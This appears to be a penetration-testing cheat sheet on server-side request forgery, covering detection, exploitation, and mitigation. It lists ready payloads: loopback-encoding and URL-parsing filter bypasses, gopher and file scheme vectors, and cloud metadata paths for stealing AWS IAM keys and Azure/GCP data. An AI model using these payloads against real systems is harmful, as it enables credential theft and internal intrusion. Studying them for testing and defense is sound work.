### What is It:
A server side vulnerability where a backend web server can be coerced into making requests to attacker-defined endpoints such as internal addresses or malicious external endpoints. 
### How to Find It
SSRF vulnerabilities typically originate from client-side source specifications such as a URL or IP. If these parameters are directly passed to the backend server via web requests then attackers may be able to control the behavior of the backend server. 

NOTE: Blind SSRF can be found by inputting a controlled IP and reviewing inbound requests from the server in the connection logs. It can be used to identify information about the internal components of the backend web server based on error messages or differences in responses.
### How to Exploit it:
If an SSRF is confirmed you may be able to conduct internal port scans or leak sensitive data internally using the `http`, `https`, `file`, or `gopher` URL schemes. In rare cases you may be able to coerce the server to download files, such as a reverse shell, that you host on a controllable endpoint and achieve remote code execution
#### Commands:

| Command                                    | Description                                              |
| ------------------------------------------ | -------------------------------------------------------- |
| `http://ADDRESS`                           | Normal HTTP request                                      |
| `https://ADDRESS`                          | Normal HTTPS request                                     |
| `file:///path/to/file`                     | LFI (Internal Data Disclosure)                           |
| `gopher://IP:PORT/_METHOD+arbitrary_bytes` | Common RCE Vector (Be Sure to URL encode entire request) |

#### Localhost & Filter Bypasses
When a blacklist blocks `127.0.0.1` or `localhost`, the same loopback address can be written many ways that the filter misses but the backend resolver still accepts. Also try the `@` and `#` URL tricks to make a payload look like it points at an allowed host.

| Bypass                                        | Description                                           |
| --------------------------------------------- | ----------------------------------------------------- |
| `localhost`, `127.1`, `0.0.0.0`, `0`          | Short / alternate loopback forms                      |
| `[::1]`, `[0:0:0:0:0:0:0:1]`                   | IPv6 loopback                                         |
| `2130706433`                                  | Decimal encoding of 127.0.0.1                         |
| `0x7f000001`                                  | Hex encoding of 127.0.0.1                             |
| `0177.0.0.1`                                  | Octal encoding of 127.0.0.1                           |
| `127.0.0.1.nip.io`                            | DNS service that resolves back to the embedded IP     |
| `http://allowed.com@127.0.0.1`                | Credential trick, real host is after the `@`          |
| `http://127.0.0.1#@allowed.com`               | Fragment trick, everything after `#` is ignored       |

#### Common SSRF Targets
Beyond internal port scanning, cloud metadata endpoints are the highest-value SSRF target and frequently leak credentials. Each provider needs its specific path (and header, for Azure/GCP).

| Target                                                                                   | Description                                               |
| ---------------------------------------------------------------------------------------- | --------------------------------------------------------- |
| `http://169.254.169.254/latest/meta-data/`                                               | AWS metadata root                                         |
| `http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE`                  | AWS IAM temporary keys (AccessKey/Secret/Token)           |
| `http://169.254.169.254/metadata/instance?api-version=2021-02-01` + `Metadata:true`      | Azure instance metadata (requires the header)             |
| `http://metadata.google.internal/computeMetadata/v1/` + `Metadata-Flavor: Google`        | GCP metadata (requires the header)                        |
| `gopher://127.0.0.1:6379/_` + raw Redis commands                                         | Interact with internal Redis for RCE/cron abuse           |

### How to Prevent It:
There are several ways to mitigate SSRF vulnerabilities:
1. Restrict remote origins to a whitelist and blacklist local or private addresses (e.g. localhost, 127.0.0.1)
2. Restrict the allowed URL schema and type to prevent unauthorized outbound requests
3. Restrict outbound server requests to untrusted domains using strict firewall rules
4. Segment the backend server away from remote attackers to prevent abuse